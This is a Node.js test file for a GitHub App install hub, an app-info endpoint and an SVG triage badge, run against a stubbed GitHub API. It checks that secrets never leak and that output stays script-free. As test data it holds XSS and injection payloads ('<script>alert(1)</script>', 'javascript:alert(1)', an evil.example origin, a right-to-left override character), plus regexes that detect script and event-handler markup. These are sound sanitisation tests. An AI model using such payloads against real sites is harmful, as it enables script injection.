// Wave 76 (Lane 2): the GitBills install hub (GET /app, GET /pilot/v1/gitbills/app-info) and the README triage shield
// (GET /badge/triage/{owner}/{repo}.svg), lib/pilot/gitbills-app-install.mjs, with /triage's App callout. A fake GitHub
// API answers every request and nothing is recorded. Every private word is assembled from pieces and every special
// character from its code point, so this file is plain ASCII and holds neither.
import {test} from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import {fileURLToPath} from 'node:url';
import {createHash, generateKeyPairSync} from 'node:crypto';
import {Pilot, PilotStore, PILOT_DENOMINATION, PilotError} from '../lib/pilot/core.mjs';
import {createPilotRoutes, PUBLIC_CACHE_MS} from '../lib/pilot/http.mjs';
import {createHandler} from '../lib/http.mjs';
import {CLIENT, ACTION_COMMIT_SHA} from '../lib/a2a.mjs';
import {PRODUCT_NAV, GITBILLS_NAV, productNav, gitBillsNav} from '../lib/pilot/product-nav.mjs';
import {STUDY_CSP} from '../lib/pilot/gitbills-study.mjs';
import {evaluateDiffPlayground} from '../lib/pilot/gitbills-check.mjs';
import {runDeepStaticSignals} from '../lib/pilot/tab-clearing.mjs';
import {auditPrDiff} from '../lib/pilot/gitbills-audit.mjs';
import {evaluatePrSlopGate} from '../lib/pilot/slop-gate.mjs';
import {createTriageResponse, triagePublicGithubRepo, TRIAGE_HEADERS} from '../lib/pilot/gitbills-triage.mjs';
import {GITHUB_WEBHOOK_PATH, mintGithubAppJwt} from '../lib/pilot/gitbills-app-webhook.mjs';
import {
  APP_INFO_PROTOCOL, APP_PAGE_PROTOCOL, APP_INFO_PATH, APP_PAGE_PATH, APP_SLUG_RE, APP_EVENTS, APP_PERMISSIONS, APP_COMMANDS,
  READONLY_WORKFLOW_PATH, APP_EXAMPLE_REPO, APP_CSP, APP_HEADERS, APP_JSON_HEADERS, APP_ERROR_HEADERS, APP_INFO_HEADERS,
  TRIAGE_BADGE_HEADERS, TRIAGE_BADGE_LIMIT, TRIAGE_BADGE_CACHE_MS, TRIAGE_BADGE_RETRY_MS, TRIAGE_BADGE_COLORS,
  githubAppOptionsFromEnv, githubAppStatus, buildGithubAppInfo, createAppInfoResponse, readOnlyWorkflowYaml,
  gradeReadOnlyWorkflow, createAppInstallResponse, triageBadgeView, renderTriageBadgeSvg, createTriageBadgeCache,
  triageBadgeResponse, triageBadgeOfflineResponse, triageBadgeLabel, standaloneReadOnlyWorkflowYaml,
} from '../lib/pilot/gitbills-app-install.mjs';
import {GITBILLS_RELEASE, GITBILLS_RELEASE_COMMIT} from '../lib/pilot/gitbills-home.mjs';

const PUBLIC_DIR = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..', 'public');
const MODULE_SOURCE = fs.readFileSync(new URL('../lib/pilot/gitbills-app-install.mjs', import.meta.url), 'utf8');
const cp = (...codes) => String.fromCodePoint(...codes);
const MIDDOT = cp(0xb7), ZWSP = cp(0x200b), RLO = cp(0x202e), BACKSLASH = cp(0x5c);
const FORBIDDEN_RE = /nanoerg|terg|ergo|test\s*coins|blockchain|on-chain|bitcoin|lightning|crypto|wallet|gas fees|tokens?|mainnet|testnet|satoshis?|\bsats\b|zcash|zatoshi|shielded/i;
// The private words the open-source sync refuses, assembled at run time so this file never holds one whole.
const PRIVATE_WORDS = [['Sup', 'erior'], ['valun-muse', '-lab'], ['Muse', ' lab'], ['fitzss/valun', '-app'], ['valun-fix', '-inbox'],
  ['Grok', ' bot'], ['grok', 'bot'], ['valun-', 'tracker'], ['TR', '-14'], ['fitzdoud', '@'], ['C:/Users/', 'fitzd'], ['/home/', 'fitzd']]
  .map(parts => parts.join(''));
const privateHit = text => PRIVATE_WORDS.find(w => text.toLowerCase().includes(w.toLowerCase())) ?? null;
const HIDDEN_RANGES = [[0xad], [0x34f], [0x61c], [0x115f, 0x1160], [0x17b4, 0x17b5], [0x180e], [0x200b, 0x200f], [0x2028, 0x202e],
  [0x2060, 0x206f], [0x3164], [0xfeff], [0xffa0], [0xe0000, 0xe007f]];
const hiddenIn = text => [...text].filter(c => HIDDEN_RANGES.some(([a, b = a]) => c.codePointAt(0) >= a && c.codePointAt(0) <= b));
const decode = s => s.replace(/&#x([0-9a-f]+);/gi, (_, h) => cp(parseInt(h, 16))).replace(/&#(\d+);/g, (_, d) => cp(Number(d)))
  .replace(/&quot;/g, '"').replace(/&apos;/g, "'").replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
// The page as a reader copies it: keepCodeWhole's no-wrap spans and line-break hints add no characters.
const unwrapped = html => html.replace(/<span class="nw">|<\/span>|<wbr>/g, '');
const SHA_PIN_RE = /^ +uses: fitzss\/valun-open@([0-9a-f]{40}) # v(\d+\.\d+\.\d+)$/m;
const VERSION = CLIENT.replace(/^valun==/, '');
const HOSTS = [
  {name: 'gitbills.com', isGitBillsHost: true, origin: 'https://gitbills.com', nav: gitBillsNav('/app'), brand: 'GitBills', label: 'gitbills triage'},
  {name: 'valun.tech', isGitBillsHost: false, origin: 'https://valun.tech', nav: productNav('/app'), brand: 'Valun', label: 'valun triage'},
];
// valun.tech's product nav names Valun's own Zcash page; everything else on either host keeps to the words.
const wordsChecked = (body, h) => (h.isGitBillsHost ? body : body.replace(h.nav, ''));
const newFileDiff = (file, text) => {
  const rows = text.split('\n');
  return [`diff --git a/${file} b/${file}`, 'new file mode 100644', 'index 0000000..1111111', '--- /dev/null', `+++ b/${file}`,
    `@@ -0,0 +1,${rows.length} @@`, ...rows.map(r => `+${r}`)].join('\n') + '\n';
};

// ---------- the App's credentials: made here, never written down ----------
const RSA_KEY = generateKeyPairSync('rsa', {modulusLength: 2048}).privateKey;
const PEM = RSA_KEY.export({type: 'pkcs8', format: 'pem'});
const PEM_PKCS1 = RSA_KEY.export({type: 'pkcs1', format: 'pem'});
const SMALL_PEM = generateKeyPairSync('rsa', {modulusLength: 1024}).privateKey.export({type: 'pkcs8', format: 'pem'});
const EC_PEM = generateKeyPairSync('ec', {namedCurve: 'prime256v1'}).privateKey.export({type: 'pkcs8', format: 'pem'});
const LOCKED_PEM = RSA_KEY.export({type: 'pkcs8', format: 'pem', cipher: 'aes-256-cbc', passphrase: ['pass', 'phrase'].join('-')});
const SECRET = ['hook', 'secret', 'value', '7f3c9a'].join('-');
const APP_ID = '987654321987';
const SLUG = 'gitbills-pr-gate';
const LIVE = Object.freeze({secret: SECRET, appId: APP_ID, privateKeyPem: PEM, appSlug: SLUG});
const NO_SLUG = Object.freeze({secret: SECRET, appId: APP_ID, privateKeyPem: PEM});
const INSTALL_URL = `https://github.com/apps/${SLUG}/installations/new`;
const INFO_KEYS = ['protocol', 'configured', 'app_slug', 'install_url', 'webhook_url', 'events', 'permissions', 'commands', 'fallback_action'];
// Wave 82: the App's commands by their GitBills name (it reads /valun as their other name).
const COMMANDS = ['/gitbills vouch <head_sha>', '/gitbills vouch <head_sha> --scout', '/gitbills unvouch', '/gitbills reject-slop', '/gitbills work-bill <bill_id>'];
// gitbills.com's Action: the standalone fitzss/gitbills release, never Valun's.
const STANDALONE_REF = `fitzss/gitbills@${GITBILLS_RELEASE_COMMIT}`;
const STANDALONE_PIN_RE = /^ +uses: fitzss\/gitbills@([0-9a-f]{40}) # (v\d+\.\d+\.\d+)$/m;

// ---------- a GitHub API stand-in ----------
const API = 'https://api.github.com';
const prOf = (repo, number, login, assoc, {title = `PR ${number}`, isPrivate = false} = {}) => ({
  number, state: 'open', title, body: '', draft: false, author_association: assoc, created_at: '2026-12-01T00:00:00Z',
  updated_at: '2026-12-05T11:00:00Z', user: {login, type: login.endsWith('[bot]') ? 'Bot' : 'User'},
  base: {ref: 'main', sha: 'b'.repeat(40), repo: {full_name: repo, private: isPrivate, visibility: isPrivate ? 'private' : 'public', default_branch: 'main'}},
  head: {ref: 'patch', sha: 'c'.repeat(40), repo: {full_name: `fork/${repo.split('/')[1]}`, private: false}},
});
const cleanDiff = n => [`diff --git a/src/mod${n}.js b/src/mod${n}.js`, 'index 1111111..2222222 100644', `--- a/src/mod${n}.js`, `+++ b/src/mod${n}.js`,
  '@@ -1,1 +1,2 @@', ' context line', `+export const mul${n} = (a, b) => a * b;`, ''].join('\n');
const HOSTILE_TITLE = `<script>alert(1)</script> & "q" ${RLO}evil`;
// A public queue: two newcomers, a maintainer, a denounced author and a newcomer with a hostile title.
const WIDGETS = Object.freeze({
  prs: [prOf('acme/widgets', 1, 'alice', 'NONE'), prOf('acme/widgets', 2, 'bob', 'NONE'), prOf('acme/widgets', 3, 'octo-owner', 'OWNER'),
    prOf('acme/widgets', 4, 'mallory', 'NONE'), prOf('acme/widgets', 5, 'carol', 'NONE', {title: HOSTILE_TITLE})],
  files: {'.github/VOUCHED.td': '-mallory spam account\n'},
});
function fakeGithub(repos = {'acme/widgets': WIDGETS}) {
  const calls = [];
  const text = (body, status = 200, headers = {}) => new Response(body, {status, headers});
  const notFound = () => text('{"message":"Not Found"}', 404);
  const fetchImpl = async (url, opts = {}) => {
    const u = String(url);
    calls.push({url: u, opts});
    const m = /^https:\/\/api\.github\.com\/repos\/([^/?]+)\/([^/?]+)(.*)$/.exec(u);
    const world = m ? repos[`${m[1]}/${m[2]}`.toLowerCase()] : null;
    if (!world) return notFound();
    const rest = m[3];
    if (world.status) return text('{"message":"x"}', world.status, world.headers ?? {});
    if (rest.startsWith('/pulls?state=open&')) return text(JSON.stringify(world.prs ?? []), 200, {'Content-Type': 'application/json'});
    if (rest === '' && world.meta) return text(JSON.stringify(world.meta), 200);
    const pr = /^\/pulls\/(\d+)$/.exec(rest);
    if (pr && opts.headers?.Accept === 'application/vnd.github.diff') return text(cleanDiff(Number(pr[1])));
    const file = /^\/contents\/(.+)\?ref=main$/.exec(rest);
    if (file && Object.hasOwn(world.files ?? {}, file[1])) return text(world.files[file[1]]);
    return notFound();
  };
  return {fetchImpl, calls};
}
const realTriage = (gh, opts = {}) => body => triagePublicGithubRepo(null, body, {fetchImpl: gh.fetchImpl, now: Date.parse('2026-12-05T12:00:00Z'), ...opts});

// ---------- XML: a strict reader for the shield's subset of SVG ----------
const NAME = '[A-Za-z_][A-Za-z0-9_.:-]*';
const REF = '&(?:amp|lt|gt|quot|apos|#[0-9]{1,7}|#x[0-9A-Fa-f]{1,6});';
const OPEN_RE = new RegExp(`^<(${NAME})((?:\\s+${NAME}\\s*=\\s*"(?:[^"<&]|${REF})*")*)\\s*(/?)>`);
const CLOSE_RE = new RegExp(`^</(${NAME})\\s*>`);
const TEXT_RE = new RegExp(`^(?:[^<&]|${REF})+`);
const ATTR_RE = new RegExp(`(${NAME})\\s*=\\s*"((?:[^"<&]|${REF})*)"`, 'g');
function xmlTree(xml) {
  const top = {name: '#document', attrs: {}, children: [], text: ''};
  const stack = [top];
  let i = 0;
  while (i < xml.length) {
    const rest = xml.slice(i);
    let m;
    if ((m = CLOSE_RE.exec(rest))) {
      const node = stack.pop();
      assert.ok(node && node !== top && node.name === m[1], `</${m[1]}> closes <${node?.name}>`);
    } else if ((m = OPEN_RE.exec(rest))) {
      const attrs = {};
      for (const a of m[2].matchAll(ATTR_RE)) {
        assert.ok(!Object.hasOwn(attrs, a[1]), `one ${a[1]} attribute`);
        attrs[a[1]] = decode(a[2]);
      }
      const node = {name: m[1], attrs, children: [], text: ''};
      stack.at(-1).children.push(node);
      if (!m[3]) stack.push(node);
    } else if ((m = TEXT_RE.exec(rest))) {
      if (stack.length === 1) assert.match(m[0], /^\s*$/, 'nothing but white space outside the root');
      else stack.at(-1).text += decode(m[0]);
    } else {
      assert.fail(`not well-formed at ${i}: ${JSON.stringify(rest.slice(0, 40))}`);
    }
    i += m[0].length;
  }
  assert.equal(stack.length, 1, 'every element is closed');
  assert.equal(top.children.length, 1, 'one root element');
  return top.children[0];
}
const walk = node => [node, ...node.children.flatMap(walk)];
function assertShield(svg, {left, right, fill}) {
  assert.ok(svg.startsWith('<svg xmlns="http://www.w3.org/2000/svg" '), 'the SVG namespace, first');
  const root = xmlTree(svg);
  assert.equal(root.name, 'svg');
  const nodes = walk(root);
  assert.deepEqual([...new Set(nodes.map(n => n.name))].sort(), ['rect', 'svg', 'text', 'title']);
  for (const node of nodes) {
    for (const [k, v] of Object.entries(node.attrs)) {
      assert.doesNotMatch(k, /^on|^style$|href$/i, `no ${k} attribute`);
      assert.doesNotMatch(v, /javascript:|url\(|data:/i, `${k}: no reference`);
    }
  }
  assert.equal(root.attrs.role, 'img');
  assert.equal(root.attrs.height, '20');
  assert.equal(root.attrs['aria-label'], `${left}: ${right}`);
  assert.equal(root.children[0].name, 'title');
  assert.ok(root.children[0].text.startsWith(`${left}: ${right}`), root.children[0].text);
  const rects = nodes.filter(n => n.name === 'rect');
  assert.equal(rects.length, 2);
  assert.equal(rects[0].attrs.fill, TRIAGE_BADGE_COLORS.label);
  assert.equal(rects[1].attrs.fill, fill);
  assert.equal(Number(root.attrs.width), Number(rects[0].attrs.width) + Number(rects[1].attrs.width));
  assert.deepEqual(nodes.filter(n => n.name === 'text').map(n => [n.text, n.attrs.fill]), [[left, '#ffffff'], [right, '#ffffff']]);
  return root;
}
// WCAG 2 contrast.
const channel = c => (c <= 0.03928 ? c / 12.92 : ((c + 0.055) / 1.055) ** 2.4);
const luminance = hex => [1, 3, 5].map(i => channel(parseInt(hex.slice(i, i + 2), 16) / 255)).reduce((s, c, i) => s + c * [0.2126, 0.7152, 0.0722][i], 0);
const contrast = (a, b) => { const [hi, lo] = [luminance(a), luminance(b)].sort((x, y) => y - x); return (hi + 0.05) / (lo + 0.05); };

// ---------- HTTP helpers ----------
function startServer(handler) {
  return new Promise(resolve => {
    const server = http.createServer(handler);
    server.listen(0, '127.0.0.1', () => resolve({server, port: server.address().port}));
  });
}
const stopServer = server => new Promise(resolve => server.close(resolve));
function req(port, method, reqPath, {host = 'gitbills.com', headers = {}} = {}) {
  return new Promise((resolve, reject) => {
    const r = http.request({hostname: '127.0.0.1', port, method, path: reqPath, headers: {Host: host, ...headers}}, res => {
      const chunks = [];
      res.on('data', c => chunks.push(c));
      res.on('end', () => {
        const text = Buffer.concat(chunks).toString('utf8');
        let json = null;
        try { json = JSON.parse(text); } catch { /* not JSON */ }
        resolve({status: res.statusCode, headers: res.headers, text, json});
      });
    });
    r.on('error', reject);
    r.end();
  });
}
// A network server (a real Pilot on a scratch store, with its own clock) with the given route settings, or none.
async function withServer(cfg, fn, {clock = () => Date.now()} = {}) {
  let dir = null, pilotRoutes = null;
  if (cfg) {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'valun-w76-2-'));
    const basis = {denomination: PILOT_DENOMINATION, nft: '0'.repeat(64), url: 'stub', allNotes: async () => []};
    const pilot = new Pilot({store: new PilotStore(dir), basis, log: () => {}, now: clock});
    pilotRoutes = createPilotRoutes({pilot, cfg: {pilotRateLimitPerMinute: 10_000, pilotIpReadLimitPerMinute: 10_000, publicCacheMs: PUBLIC_CACHE_MS, ...cfg}});
  }
  const {server, port} = await startServer(createHandler({service: {}, mcp: {}, cfg: {}, publicDir: PUBLIC_DIR, pilotRoutes}));
  try { return await fn(port); } finally {
    await stopServer(server);
    if (dir) fs.rmSync(dir, {recursive: true, force: true});
  }
}

// ======================================================================================================================
// Constants and headers
// ======================================================================================================================
test('constants: protocols, paths, the App\'s events, permissions and commands, /study\'s CSP and the shield\'s headers', () => {
  assert.deepEqual([APP_INFO_PROTOCOL, APP_PAGE_PROTOCOL], ['gitbills-app-info/1', 'gitbills-app-install/1']);
  assert.deepEqual([APP_INFO_PATH, APP_PAGE_PATH, READONLY_WORKFLOW_PATH], ['/pilot/v1/gitbills/app-info', '/app', '.github/workflows/gitbills-gate-readonly.yml']);
  assert.deepEqual([...APP_EVENTS], ['pull_request', 'issue_comment', 'repository']);
  assert.deepEqual({...APP_PERMISSIONS}, {metadata: 'read', contents: 'read', pull_requests: 'write', checks: 'write', issues: 'read'});
  assert.deepEqual([...APP_COMMANDS], COMMANDS);
  for (const frozen of [APP_EVENTS, APP_PERMISSIONS, APP_COMMANDS, APP_HEADERS, APP_JSON_HEADERS, APP_ERROR_HEADERS, APP_INFO_HEADERS,
    TRIAGE_BADGE_HEADERS, TRIAGE_BADGE_COLORS]) assert.ok(Object.isFrozen(frozen));
  assert.equal(APP_CSP, STUDY_CSP, '/study\'s policy');
  assert.ok(APP_CSP.includes("script-src 'none'") && APP_CSP.includes("default-src 'none'") && APP_CSP.includes("connect-src 'none'"));
  assert.deepEqual(APP_HEADERS, {'Content-Type': 'text/html; charset=utf-8', 'Content-Security-Policy': APP_CSP, 'X-Content-Type-Options': 'nosniff',
    'Referrer-Policy': 'no-referrer', 'Cache-Control': 'public, max-age=60'});
  assert.deepEqual(TRIAGE_BADGE_HEADERS, {'Content-Type': 'image/svg+xml; charset=utf-8', 'Content-Security-Policy': "default-src 'none'; style-src 'none'; sandbox",
    'X-Content-Type-Options': 'nosniff', 'Cache-Control': 'public, max-age=300'});
  assert.equal(APP_INFO_HEADERS['Access-Control-Allow-Origin'], '*');
  assert.deepEqual([TRIAGE_BADGE_LIMIT, TRIAGE_BADGE_CACHE_MS, TRIAGE_BADGE_RETRY_MS], [10, 600_000, 60_000]);
  assert.equal(APP_EXAMPLE_REPO, 'fastapi/fastapi');
  for (const slug of ['a', 'gitbills', 'gitbills-pr-gate', '0x', 'a'.repeat(100)]) assert.match(slug, APP_SLUG_RE);
  for (const slug of ['', '-a', 'A', 'a_b', 'a.b', 'a b', 'a'.repeat(101), `a${ZWSP}b`]) assert.doesNotMatch(slug, APP_SLUG_RE);
});

// ======================================================================================================================
// GET /pilot/v1/gitbills/app-info
// ======================================================================================================================
test('app-info: the exact descriptor, host-aware webhook URL, SHA-pinned fallback Action, the same bytes every time', () => {
  for (const h of HOSTS) {
    for (const [app, configured, slug] of [[{}, false, null], [NO_SLUG, true, null], [LIVE, true, SLUG]]) {
      const r = createAppInfoResponse({origin: h.origin, isGitBillsHost: h.isGitBillsHost, app, client: CLIENT});
      assert.equal(r.status, 200);
      assert.equal(r.headers, APP_INFO_HEADERS);
      assert.match(r.body, /^[\x20-\x7e]+$/);
      const j = JSON.parse(r.body);
      assert.deepEqual(Object.keys(j), INFO_KEYS, 'the fields, in order');
      assert.deepEqual(j, {
        protocol: 'gitbills-app-info/1', configured, app_slug: slug, install_url: configured && slug ? INSTALL_URL : null,
        webhook_url: `${h.origin}${GITHUB_WEBHOOK_PATH}`,
        events: ['pull_request', 'issue_comment', 'repository'],
        permissions: {metadata: 'read', contents: 'read', pull_requests: 'write', checks: 'write', issues: 'read'},
        commands: COMMANDS,
        fallback_action: h.isGitBillsHost ? {uses: STANDALONE_REF, client: `gitbills==${GITBILLS_RELEASE.slice(1)}`}
          : {uses: `fitzss/valun-open@${ACTION_COMMIT_SHA}`, client: CLIENT},
      });
      if (h.isGitBillsHost) assert.doesNotMatch(r.body, /valun/i, 'gitbills.com names no Valun release');
      assert.equal(createAppInfoResponse({origin: h.origin, isGitBillsHost: h.isGitBillsHost, app, client: CLIENT}).body, r.body, 'deterministic');
      assert.doesNotMatch(r.body, FORBIDDEN_RE);
      assert.equal(privateHit(r.body), null);
    }
  }
  assert.equal(GITHUB_WEBHOOK_PATH, '/pilot/v1/gitbills/github-webhook');
  // A bad origin falls back to the host's own; an override SHA reaches the fallback only in its exact shape.
  assert.equal(buildGithubAppInfo({origin: 'javascript:alert(1)', isGitBillsHost: true}).webhook_url, 'https://gitbills.com/pilot/v1/gitbills/github-webhook');
  assert.equal(buildGithubAppInfo({origin: 'https://evil.example/x', isGitBillsHost: false}).webhook_url, 'https://valun.tech/pilot/v1/gitbills/github-webhook');
  assert.equal(buildGithubAppInfo({actionSha: 'b'.repeat(40)}).fallback_action.uses, `fitzss/valun-open@${'b'.repeat(40)}`);
  for (const bad of ['main', 'v0.9.18', 'B'.repeat(40), 'b'.repeat(39), `${'b'.repeat(40)}\n`, null, 42]) {
    assert.equal(buildGithubAppInfo({actionSha: bad}).fallback_action.uses, `fitzss/valun-open@${ACTION_COMMIT_SHA}`, String(bad));
  }
  for (const client of ['valun==0.9', 'valun==0.9.18"><b>', null, 7]) assert.equal(buildGithubAppInfo({client}).fallback_action.client, CLIENT, String(client));
  assert.equal(buildGithubAppInfo({client: 'valun==1.2.3'}).fallback_action.client, 'valun==1.2.3');
  // On gitbills.com neither the client pin nor an override SHA reaches the standalone release's fallback.
  assert.deepEqual(buildGithubAppInfo({isGitBillsHost: true, client: 'valun==1.2.3', actionSha: 'b'.repeat(40)}).fallback_action,
    {uses: STANDALONE_REF, client: `gitbills==${GITBILLS_RELEASE.slice(1)}`});
});

test('app-info: configured is true exactly when the webhook route can run as the App (id, secret, an RSA key of 2048 bits or more)', () => {
  const status = app => githubAppStatus(app).configured;
  assert.equal(status(NO_SLUG), true);
  assert.equal(status({...NO_SLUG, privateKeyPem: PEM_PKCS1}), true, 'a PKCS#1 key');
  assert.equal(status({...NO_SLUG, appId: 987654321}), true, 'a numeric id');
  assert.equal(status({...NO_SLUG, secret: new Uint8Array([1, 2, 3])}), true, 'a byte secret, as the route takes one');
  for (const [label, app] of [
    ['nothing', {}], ['no id', {...NO_SLUG, appId: undefined}], ['no secret', {...NO_SLUG, secret: undefined}], ['no key', {...NO_SLUG, privateKeyPem: undefined}],
    ['empty secret', {...NO_SLUG, secret: ''}], ['empty byte secret', {...NO_SLUG, secret: new Uint8Array(0)}],
    ['id 0', {...NO_SLUG, appId: '0'}], ['id 01', {...NO_SLUG, appId: '01'}], ['id -1', {...NO_SLUG, appId: '-1'}], ['id 1.5', {...NO_SLUG, appId: '1.5'}],
    ['id abc', {...NO_SLUG, appId: 'abc'}], ['id of 20 digits', {...NO_SLUG, appId: '1'.repeat(20)}], ['id with a space', {...NO_SLUG, appId: ' 123'}],
    ['id 1e3', {...NO_SLUG, appId: 1e21}], ['a 1024-bit key', {...NO_SLUG, privateKeyPem: SMALL_PEM}], ['an EC key', {...NO_SLUG, privateKeyPem: EC_PEM}],
    ['a key behind a passphrase', {...NO_SLUG, privateKeyPem: LOCKED_PEM}], ['not a key', {...NO_SLUG, privateKeyPem: 'not a key'}],
    ['a broken key', {...NO_SLUG, privateKeyPem: PEM.replace(/[A-Za-z]{20}/, 'x')}], ['an array', []], ['null', null],
  ]) assert.equal(status(app), false, label);
  // The same keys the webhook's own JWT minting takes or refuses (gitbills-app-webhook.mjs mintGithubAppJwt).
  for (const [pem, usable] of [[PEM, true], [PEM_PKCS1, true], [SMALL_PEM, false], [EC_PEM, false], [LOCKED_PEM, false]]) {
    const mints = (() => { try { mintGithubAppJwt({appId: APP_ID, privateKeyPem: pem}); return true; } catch { return false; } })();
    assert.equal(mints, usable);
    assert.equal(status({...NO_SLUG, privateKeyPem: pem}), usable);
  }
});

test('app-info: the slug is published only as [a-z0-9][a-z0-9-]{0,99} with no forbidden word; the install link needs both', () => {
  assert.deepEqual(githubAppStatus(LIVE), {configured: true, app_slug: SLUG, install_url: INSTALL_URL});
  assert.deepEqual(githubAppStatus({appSlug: SLUG}), {configured: false, app_slug: SLUG, install_url: null}, 'a slug alone links nowhere');
  for (const bad of ['GitBills', '-gate', 'gate_app', 'gate.app', 'gate app', 'a'.repeat(101), `gate${ZWSP}app`, `gate${RLO}`, 'gate/../x',
    'gitbills-wallet', 'pay-token-gate', 'zcash-pr', 'gitbills-testnet', 'ergo-gate', 'lightning-app', '', 42]) {
    const s = githubAppStatus({...NO_SLUG, appSlug: bad});
    assert.deepEqual(s, {configured: true, app_slug: null, install_url: null}, JSON.stringify(bad));
  }
});

test('app-info: read from the environment as the webhook route reads it; no secret, key, digest or id ever in an answer', () => {
  const env = {GITBILLS_GITHUB_WEBHOOK_SECRET: `  ${SECRET} `, GITBILLS_GITHUB_APP_ID: ` ${APP_ID} `,
    GITBILLS_GITHUB_APP_PRIVATE_KEY: PEM.trim().split('\n').join(`${BACKSLASH}n`), GITBILLS_GITHUB_APP_SLUG: ` ${SLUG} `, GITHUB_TOKEN: 'unrelated-value'};
  const options = githubAppOptionsFromEnv(env);
  assert.deepEqual(Object.keys(options).sort(), ['appId', 'appSlug', 'privateKeyPem', 'secret']);
  assert.deepEqual(githubAppStatus(options), {configured: true, app_slug: SLUG, install_url: INSTALL_URL});
  assert.deepEqual(githubAppStatus(githubAppOptionsFromEnv({})), {configured: false, app_slug: null, install_url: null});
  assert.deepEqual(githubAppStatus(githubAppOptionsFromEnv(null)), {configured: false, app_slug: null, install_url: null});
  assert.deepEqual(githubAppStatus(githubAppOptionsFromEnv({...env, GITBILLS_GITHUB_WEBHOOK_SECRET: '   '})).configured, false);

  const digests = [SECRET, PEM].flatMap(v => ['sha256', 'sha1', 'md5'].map(alg => createHash(alg).update(v).digest('hex')));
  const pemBody = PEM.replace(/-----[^-]+-----/g, '').replace(/\s+/g, '');
  const answers = [];
  for (const h of HOSTS) {
    answers.push(createAppInfoResponse({origin: h.origin, isGitBillsHost: h.isGitBillsHost, app: options}).body);
    for (const q of ['', 'format=json', 'repo=acme/widgets']) answers.push(createAppInstallResponse(q, {origin: h.origin, isGitBillsHost: h.isGitBillsHost, app: options}).body);
    answers.push(createTriageResponse('format=json', {origin: h.origin, isGitBillsHost: h.isGitBillsHost, githubApp: githubAppStatus(options)}).body);
    answers.push(createTriageResponse('', {origin: h.origin, isGitBillsHost: h.isGitBillsHost, githubApp: githubAppStatus(options)}).body);
  }
  for (const body of answers) {
    assert.ok(!body.includes(SECRET), 'the secret');
    assert.ok(!body.includes(APP_ID), 'the App id');
    for (const d of digests) assert.ok(!body.includes(d) && !body.includes(d.slice(0, 16)), 'a digest of the secret or the key');
    for (let i = 0; i + 24 <= pemBody.length; i += 24) assert.ok(!body.includes(pemBody.slice(i, i + 24)), 'any piece of the key');
    assert.ok(!body.includes('PRIVATE KEY') && !body.includes('unrelated-value'));
  }
});

// ======================================================================================================================
// GET /app: the install hub
// ======================================================================================================================
test('/app: no script, /study\'s CSP, each host\'s nav and card, three paths side by side, nothing forbidden or private', () => {
  for (const h of HOSTS) {
    for (const app of [{}, NO_SLUG, LIVE]) {
      const r = createAppInstallResponse('', {origin: h.origin, isGitBillsHost: h.isGitBillsHost, app, client: CLIENT});
      const html = r.body;
      assert.equal(r.status, 200);
      assert.equal(r.headers, APP_HEADERS);
      assert.ok(html.startsWith('<!doctype html>\n<html lang="en">'));
      assert.ok(html.includes(`<meta http-equiv="Content-Security-Policy" content="${APP_CSP.replace(/'/g, '&#39;')}">`));
      assert.doesNotMatch(html, /<script\b|<style\b|\sstyle\s*=|\son[a-z]+\s*=|javascript:|<iframe|<object|<embed/i);
      assert.ok(html.includes(`<nav aria-label="Main">${h.nav}</nav>`), `${h.name}: its own nav`);
      // Wave 78: /app is GITBILLS_NAV's install hub, the page's one aria-current on gitbills.com; PRODUCT_NAV has none.
      assert.equal((html.match(/aria-current/g) ?? []).length, h.isGitBillsHost ? 1 : 0, `${h.name}: aria-current`);
      if (h.isGitBillsHost) assert.ok(html.includes('<a href="/app" aria-current="page">Install</a>'));
      assert.ok(html.includes(`<a class="brand" href="/">${h.brand}</a>`));
      assert.ok(html.includes(`<link rel="canonical" href="${h.origin}/app">`));
      assert.ok(html.includes(`<meta property="og:image" content="${h.origin}/${h.isGitBillsHost ? 'gitbills-gate-og.png' : 'og.png'}">`));
      const paths = [...html.matchAll(/<li class="path( live)?">\n<p class="eyebrow">(Path \d) &middot; ([^<]+)<\/p>/g)].map(m => [m[2], m[3]]);
      assert.deepEqual(paths, [['Path 1', 'Zero YAML'], ['Path 2', 'Read-only Action'], ['Path 3', 'Zero install']]);
      assert.ok(html.includes('<ol class="paths">'));
      const hit = FORBIDDEN_RE.exec(wordsChecked(html, h));
      assert.equal(hit, null, `${h.name}: ${hit && html.slice(hit.index - 50, hit.index + 50)}`);
      assert.equal(privateHit(html), null);
      assert.deepEqual(hiddenIn(html), []);
      const json = createAppInstallResponse('format=json', {origin: h.origin, isGitBillsHost: h.isGitBillsHost, app, client: CLIENT});
      assert.doesNotMatch(json.body, FORBIDDEN_RE);
      assert.equal(privateHit(json.body), null);
    }
  }
  // GITBILLS_NAV (Wave 83's five links) ends with /app (Install); PRODUCT_NAV is as Wave 75 left it (W74-RT-09 holds both whole).
  assert.ok(!PRODUCT_NAV.some(([href]) => href === '/app') && GITBILLS_NAV.at(-1)[0] === '/app');
  assert.equal(GITBILLS_NAV.length, 5);
  assert.equal(PRODUCT_NAV.length, 14);
});

test('/app Path 1: one click when configured with a slug; otherwise the honest pending state, never a link', () => {
  for (const h of HOSTS) {
    const opts = {origin: h.origin, isGitBillsHost: h.isGitBillsHost, client: CLIENT};
    const live = createAppInstallResponse('', {...opts, app: LIVE});
    assert.equal(live.payload.paths[0].status, 'live');
    assert.equal(live.payload.paths[0].install_url, INSTALL_URL);
    const button = `<a class="btn primary" href="${INSTALL_URL}">Install GitHub App &rarr;</a>`;
    assert.equal(live.body.split(button).length - 1, 2, 'on the card and in its section');
    assert.ok(live.body.includes('<li class="path live">\n<p class="eyebrow">Path 1'));
    assert.ok(unwrapped(live.body).includes(`App: <code>${SLUG}</code>.`));

    const pendingSlug = createAppInstallResponse('', {...opts, app: NO_SLUG});
    assert.equal(pendingSlug.payload.paths[0].status, 'webhook_live_slug_pending');
    assert.ok(pendingSlug.body.includes('Webhook endpoint live; official App slug pending configuration. Use Path 2 (Read-Only Action) today, or a repository webhook on a server you run.'));

    for (const app of [{}, {appSlug: SLUG}, {...LIVE, privateKeyPem: SMALL_PEM}]) {
      const pending = createAppInstallResponse('', {...opts, app});
      assert.equal(pending.payload.paths[0].status, 'pending_configuration');
      assert.ok(pending.body.includes('The official GitBills App is pending configuration on this server.'));
    }
